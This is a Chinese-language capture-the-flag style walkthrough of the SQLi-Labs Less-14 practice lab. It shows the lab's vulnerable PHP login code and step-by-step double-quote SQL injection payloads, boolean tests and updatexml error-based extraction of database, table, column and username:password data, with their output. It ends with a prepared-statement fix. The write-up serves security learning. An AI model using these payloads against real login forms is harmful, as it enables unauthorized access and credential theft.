# SQLi-Labs Less-14 POST 双引号盲注 通关笔记

> L14 = L13 换成了双引号 + 不带括号。
>
> 信号一样：**flag 图片 + SQL 报错**。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-14 (POST - Double Injection - Double quote - String) |
| 地址 | `http://localhost/sqli-labs/Less-14/` |
| 传参 | POST（`uname` / `passwd`） |
| 类型 | 字符型 + **双引号**（无括号） |
| 回显位 | ❌ 没有 |
| 报错输出 | ✅ 有 |

---

## 二、后台代码

```php
$uname = $_POST['uname'];
$uname = '"'.$uname.'"';
$sql="SELECT username, password FROM users
      WHERE username=$uname and password=$passwd LIMIT 0,1";
```

**等价于：**

```sql
WHERE username="$uname" and password="$passwd"
```

**闭合符 = `"`（注意：没有括号，和 L13 不同）**

### 2.1 输出逻辑

```php
if($row){
    // 用户名密码都被注释掉了
    echo '<img src="../images/flag.jpg" />';   // 只有一张图
}else{
    print_r(mysqli_error($con1));
}
```

---

## 三、我的解题步骤

### 步骤 1：确认成功信号

```
uname=1" or 1=1 -- 
passwd=x
```

实测：**出现 flag 图片。**

### 步骤 2：确认为假

```
uname=1" and 1=2 -- 
passwd=x
```

实测：**没有 flag 图片。**

### 步骤 3：报错注入爆库

```
uname=1" and updatexml(1,concat(0x7e,database()),1) -- 
passwd=x
```

实测：

```
XPATH syntax error: '~security~'
```

### 步骤 4：爆表

```
uname=1" and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) -- 
```

实测：

```
~emails,referers,uagents,users~
```

### 步骤 5：爆字段

```
uname=1" and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) -- 
```

实测：

```
~id,username,password~
```

### 步骤 6：爆数据

```
uname=1" and updatexml(1,concat(0x7e,
(select concat(username,0x3a,password) from users limit 0,1),0x7e),1) -- 
```

实测：

```
~Dumb:Dumb~
```

---

## 四、原理分析

### 4.1 为什么单引号不行

```sql
-- 输入 1'
WHERE username="1'" and password="x"
                └─┬─┘
             完整字符串 "1'"
```

**单引号在双引号里是普通字符，不会闭合。**

**必须用 `"` 才能关掉字符串。**

### 4.2 为什么没有括号

**L13 的 SQL 是 `('$uname')`，L14 是 `"$uname"`。**

**后台只是加引号，没加括号。**

**所以闭合只要 `"`，不要 `")`。**

### 4.3 两个信号

| 信号 | 用什么方法 |
| --- | --- |
| flag 图片有无 | 布尔盲注 |
| `mysqli_error()` | **报错注入（首选）** |

---

## 五、L12 / L13 / L14 三关对比

| | L12 | L13 | **L14** |
| --- | --- | --- | --- |
| 闭合 | `")` | `')` | **`"`** |
| 括号 | 有 | 有 | **无** |
| 回显位 | ✅ 有 | ❌ 无 | ❌ 无 |
| 成功信号 | 用户名密码 | flag 图 | **flag 图** |
| 方法 | union | 报错/盲注 | **报错/盲注** |

### 5.1 一句话记三关

| 关卡 | 记忆点 |
| --- | --- |
| L12 | 双引号 + 括号 + **能看数据** |
| L13 | 单引号 + 括号 + **只能看图片** |
| L14 | 双引号 + **没括号** + 只能看图片 |

---

## 六、踩坑

### 坑 1：照抄 L13 的 `')`

**L14 没有括号，写成 `')` 会报语法错。**

**闭合是 `"`，不是 `")`。**

### 坑 2：以为有回显

**用户名密码都被注释掉了，union 拿不到东西。**

### 坑 3：找不到"成功"的标志

**成功 = HTML 里出现 `flag.jpg`。**

**按 F12 搜一下就知道。**

### 坑 4：`-- ` 的空格

**POST body 里用 `-- `，别用 `--+`。**

---

## 七、防御

```php
$stmt = $mysqli->prepare(
  "SELECT username, password FROM users WHERE username=? AND password=? LIMIT 0,1");
$stmt->bind_param('ss', $uname, $passwd);
$stmt->execute();
```

**再加上：不显示 SQL 报错、密码用 `password_hash()` 存。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `"` |
| 回显位 | 无 |
| 成功信号 | flag 图片 |
| 方法 | 报错注入（`updatexml`） |
| 库名 | `security` |

**一句话**：

> **L14 = L13 去掉括号、换成双引号。**
>
> **信号还是那两个：一张图、一条报错。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
